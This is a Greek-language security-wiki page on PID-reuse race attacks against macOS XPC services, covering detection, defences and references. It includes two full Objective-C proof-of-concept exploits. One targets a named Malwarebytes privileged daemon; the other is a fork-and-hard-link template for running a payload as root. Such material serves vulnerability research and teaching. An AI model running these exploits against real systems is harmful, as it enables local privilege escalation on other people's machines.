# <span class="translation-source-anchor" id="macos-pid-reuse"></span>Επαναχρησιμοποίηση PID στο macOS

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>Επαναχρησιμοποίηση PID

Όταν μια υπηρεσία **XPC** στο macOS πιστοποιεί την ταυτότητα ενός καλούντος επιλύοντας το **PID** του, αντί να χρησιμοποιεί διαπιστευτήρια συνδεδεμένα με το μήνυμα που έλαβε, ενδέχεται να είναι ευάλωτη σε επίθεση επαναχρησιμοποίησης PID. Η πρακτική μέθοδος δεν είναι να περιμένει κανείς να γίνει επαναφορά του χώρου ονομάτων PID: ο εισβολέας στέλνει ένα αίτημα XPC και καλεί αμέσως τη **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** με `POSIX_SPAWN_SETEXEC`, αντικαθιστώντας την εικόνα διεργασίας του εισβολέα με ένα **επιτρεπόμενο δυαδικό αρχείο, διατηρώντας παράλληλα το PID**.<sup>[[1]](#references)[[2]](#references)</sup>

Αν ο διακομιστής αφαιρέσει το αίτημα από την ουρά και μόνο τότε αντιστοιχίσει αυτό το αριθμητικό PID σε μια ενεργή διεργασία για ελέγχους υπογραφής κώδικα, δικαιωμάτων, διαδρομής ή γονικής διεργασίας, θα δει το δυαδικό αρχείο αντικατάστασης αντί για τη διεργασία που έστειλε το μήνυμα. Το `POSIX_SPAWN_START_SUSPENDED` διατηρεί τη έμπιστη διεργασία αντικατάστασης ενεργή και σταθερή όσο ο διακομιστής εκτελεί τον έλεγχο.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>Τι ακριβώς αποτελεί αντικείμενο της συνθήκης ανταγωνισμού

Η ευάλωτη ακολουθία είναι μια **συνθήκη TOCTOU στην ταυτότητα του μηνύματος**, όχι απλώς «τα PID μπορούν να επαναληφθούν»:<sup>[[1]](#references)[[2]](#references)</sup>

1. Μια διεργασία εισβολέα εγκαθιδρύει ή συνεχίζει μια σύνδεση XPC και τοποθετεί στην ουρά το προνομιούχο αίτημα.
2. Πριν η υπηρεσία μετατρέψει το PID της σύνδεσης σε `SecCodeRef` ή σε άλλο αντικείμενο διεργασίας, ο εισβολέας αντικαθιστά την ίδια διεργασία με ένα εγκεκριμένο εκτελέσιμο αρχείο χρησιμοποιώντας το `POSIX_SPAWN_SETEXEC`.
3. Η υπηρεσία επικυρώνει την εγκεκριμένη εικόνα που είναι εκείνη τη στιγμή συνδεδεμένη με αυτό το PID και, στη συνέχεια, αποστέλλει το ήδη τοποθετημένο στην ουρά αίτημα που ελέγχει ο εισβολέας.

Κάθε μετατροπή PID σε ροή δεδομένων εξουσιοδότησης είναι ύποπτη: τα `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` ή `audit_token_to_pid` ακολουθούμενα από `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`, τα `proc_pidpath`, `NSRunningApplication(processIdentifier:)` ή ένας προσαρμοσμένος επαληθευτής υπογραφής. Δεν αρκεί ένα PID που χρησιμοποιείται μόνο για καταγραφή· επιβεβαιώστε ότι επηρεάζει την απόφαση αποδοχής ή απόρριψης. Ελέγξτε επίσης τις διαδρομές σφαλμάτων: η προσπάθεια πρώτα με αναζήτηση μέσω audit token, αλλά **η επαναφορά στο PID σε περίπτωση αποτυχίας** , επαναφέρει την ίδια συνθήκη ανταγωνισμού. Αυτό το μοτίβο εφεδρικής επιλογής εμφανίστηκε σε ανάλυση του 2026 για τις προνομιούχες υπηρεσίες XPC της Intego.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>Γρήγορη στατική και δυναμική διαλογή

Ξεκινήστε από τον χειριστή σύνδεσης και ανιχνεύστε κάθε κλήση που παράγει PID έως τους ελέγχους υπογραφής κώδικα, δικαιωμάτων, διαδρομής εκτελέσιμου αρχείου ή έκδοσης. Αυτές οι εντολές προσφέρουν μια γρήγορη πρώτη εξέταση ενός πιθανού βοηθητικού προγράμματος· τα δυαδικά αρχεία χωρίς σύμβολα εξακολουθούν συνήθως να αποκαλύπτουν εισαγόμενα σύμβολα, επιλογείς Objective-C ή διαγνωστικές συμβολοσειρές:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

Κατά τη διάρκεια μιας ελεγχόμενης δοκιμής, θέστε σημεία διακοπής ή άγκιστρα τόσο στην πηγή PID όσο και στον επαληθευτή της. Μια κλήση του `xpc_connection_get_pid` ή του `-processIdentifier` αποτελεί μόνο ένδειξη· το χρήσιμο στοιχείο είναι μια μεταγενέστερη αναζήτηση του **ίδιου ακέραιου αριθμού** , αφού έχει ληφθεί το αίτημα. Το Frida μπορεί επιπλέον να θέσει άγκιστρα στον ειδικό για την εφαρμογή επαληθευτή και στον προνομιούχο επιλογέα, ώστε να μετρηθεί αν ο επιλογέας εκτελείται όταν κερδίζει η συνθήκη ανταγωνισμού PID.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>Παράδειγμα εκμετάλλευσης

Αν εντοπίσετε τη συνάρτηση **`shouldAcceptNewConnection`** ή μια συνάρτηση που καλείται από αυτήν να **καλεί** **`processIdentifier`** και να μην καλεί την **`auditToken`**. Πιθανότατα αυτό σημαίνει ότι **επαληθεύει το PID της διεργασίας** και όχι το διακριτικό ελέγχου.\
Όπως, για παράδειγμα, σε αυτήν την εικόνα (από την αναφορά):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

Δείτε αυτό το παράδειγμα εκμετάλλευσης (επίσης από την αναφορά) για να δείτε τα 2 μέρη της:<sup>[[1]](#references)</sup>

- Ένα που **δημιουργεί πολλές διεργασίες-διακλαδώσεις**
- **Κάθε διεργασία-διακλάδωση** θα **στείλει** το **φορτίο** στην υπηρεσία XPC, ενώ θα εκτελεί το **`posix_spawn`** αμέσως μετά την αποστολή του μηνύματος.

> [!CAUTION]
> Κατά τον ανταγωνισμό με το `fork()` από διεργασία Objective-C, εκκινήστε την εκμετάλλευση έχοντας ορίσει το `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES` ή ενσωματώστε τον δείκτη `__objc_fork_ok`:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
Πρώτη επιλογή: χρήση **`NSTasks`** και ορίσματος για την εκκίνηση των θυγατρικών διεργασιών που θα εκμεταλλευτούν τη συνθήκη ανταγωνισμού RC

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
Αυτό το παράδειγμα χρησιμοποιεί απευθείας **`fork`** για την εκκίνηση **θυγατρικών διεργασιών που θα εκμεταλλευτούν τη συνθήκη ανταγωνισμού PID** και, στη συνέχεια, θα εκμεταλλευτούν **μια άλλη συνθήκη ανταγωνισμού μέσω ενός σκληρού συνδέσμου:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>Κάνοντας τη συνθήκη ανταγωνισμού αναπαραγώγιμη

Τα παρακάτω σημεία ρύθμισης επανέρχονται σε επιτυχημένες εκμεταλλεύσεις επαναχρησιμοποίησης PID και σε πρόσφατες δοκιμές προνομιούχων βοηθητικών προγραμμάτων:<sup>[[1]](#references)[[3]](#references)</sup>

- Στείλτε το αίτημα και καλέστε αμέσως το `posix_spawn`· **μην** περιμένετε την απάντηση. Το αίτημα πρέπει να έχει ήδη μπει στην ουρά όταν ο διακομιστής αναζητήσει το PID, αφού γίνει η αντικατάσταση του εκτελέσιμου αρχείου.
- Διατηρήστε μαζί τα `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED`. Η πρώτη σημαία διατηρεί το PID της διεργασίας που συμμετέχει στη συνθήκη ανταγωνισμού· η δεύτερη εμποδίζει τον έγκυρο στόχο να τερματιστεί ή να αλλάξει κατάσταση πριν από την επικύρωση.
- Χρησιμοποιήστε αρκετές βραχύβιες διεργασίες ανταγωνισμού και επαναλάβετε ολόκληρη τη σειρά σύνδεσης/αιτήματος/εκτέλεσης. Ο βέλτιστος αριθμός εξαρτάται από τον στόχο· οι υπερβολικά πολλές θυγατρικές διεργασίες μπορεί να επιβραδύνουν την υπηρεσία και να επιδεινώσουν το χρονικό παράθυρο.
- Το εκτελέσιμο αρχείο αντικατάστασης πρέπει να ικανοποιεί **όλες** τις απαιτήσεις του διακομιστή. Όπου είναι δυνατόν, επαναχρησιμοποιήστε το νόμιμο δυαδικό αρχείο του προγράμματος-πελάτη και ελέγξτε πρώτα την καθορισμένη απαίτησή του με την εντολή `codesign -d -r- "/path/to/client.app"`.
- Καλέστε πρώτα έναν ακίνδυνο εξαγόμενο επιλογέα ή μια μέθοδο μόνο για ανάγνωση. Έτσι διαχωρίζετε την επιτυχή παράκαμψη του ελέγχου ταυτότητας από την επιτυχή εκμετάλλευση ενός μεταγενέστερου προνομιούχου πρωτογενούς μηχανισμού.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>Αποφυγή της γέφυρας PID

Στο macOS 13 και νεότερες εκδόσεις, το Foundation παρέχει το `-[NSXPCConnection setCodeSigningRequirement:]`. Ορίστε την απαίτηση για τον ομότιμο ακριβώς μία φορά και **πριν από** την κλήση του `resume`· οι κακοσχηματισμένες συμβολοσειρές απαίτησης προκαλούν εξαίρεση (ή μοιραίο σφάλμα στη Swift), ενώ ένα μήνυμα από ομότιμο που δεν ικανοποιεί την απαίτηση ακυρώνει τη σύνδεση. Έτσι, το XPC μπορεί να επιβάλλει την ταυτότητα κώδικα του ομότιμου χωρίς ο κώδικας της εφαρμογής να επιλύει PID.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

Για το σύγχρονο API ακροατή χαμηλού επιπέδου στο macOS 26 και νεότερες εκδόσεις, το `xpc_listener_set_peer_requirement` εφαρμόζει ένα επικυρωμένο `xpc_peer_requirement_t` όσο ο ακροατής είναι ανενεργός. Το XPC απορρίπτει τα αιτήματα που δεν πληρούν την απαίτηση· οι συνεδρίες ομότιμων που δημιουργούνται από τον ακροατή **δεν** την κληρονομούν, επομένως εφαρμόστε επίσης κατάλληλη απαίτηση συνεδρίας όταν αυτές οι συνεδρίες εξουσιοδοτούν προνομιούχες λειτουργίες.<sup>[[7]](#references)</sup>

> [!WARNING]
> Μην προσπαθήσετε να «διορθώσετε» αυτό το πρόβλημα αντιγράφοντας ένα διακριτικό ελέγχου και κατόπιν μετατρέποντάς το ξανά σε PID για την πραγματική αναζήτηση `SecCode`. Διατηρήστε την ταυτότητα που προκύπτει από το audit token έως τη λήψη της απόφασης εξουσιοδότησης ή χρησιμοποιήστε από άκρη σε άκρη ένα API απαιτήσεων ομοτίμου XPC.<sup>[[2]](#references)[[6]](#references)</sup> Τα API audit token για ολόκληρη τη σύνδεση έχουν επίσης μια διακριτή κατηγορία συνθηκών ανταγωνισμού, που καλύπτεται στην επίθεση [macOS xpc_connection_get_audit_token](macos-xpc_connection_get_audit_token-attack.md).

## <span class="translation-source-anchor" id="other-examples"></span>Άλλα παραδείγματα

- [**Intego X9: Γιατί το antivirus του macOS δεν πρέπει να εμπιστεύεται τα PID**](https://blog.quarkslab.com/intego_lpe_macos_2.html) - LPE εναντίον του προνομιούχου βοηθητικού προγράμματος ενός AV, το οποίο ταυτοποιούσε τους πελάτες μέσω PID.<sup>[[3]](#references)</sup>
- [**Εκμετάλλευση της υπηρεσίας XPC του GOG Galaxy για κλιμάκωση προνομίων στο macOS**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Το Rootpipe ξαναγεννιέται (Μέρος II)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Πηγές

- [1] [Μάθετε την εκμετάλλευση XPC - Μέρος 2: Πείτε όχι στο PID!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [Μην εμπιστεύεστε το PID! Ιστορίες ενός απλού σφάλματος λογικής και πού να το βρείτε - Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: Γιατί το antivirus του macOS δεν πρέπει να εμπιστεύεται τα PID](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [Εκμετάλλευση της υπηρεσίας XPC του GOG Galaxy για κλιμάκωση προνομίων στο macOS](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Το Rootpipe ξαναγεννιέται (Μέρος II)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple Developer — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple Developer — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
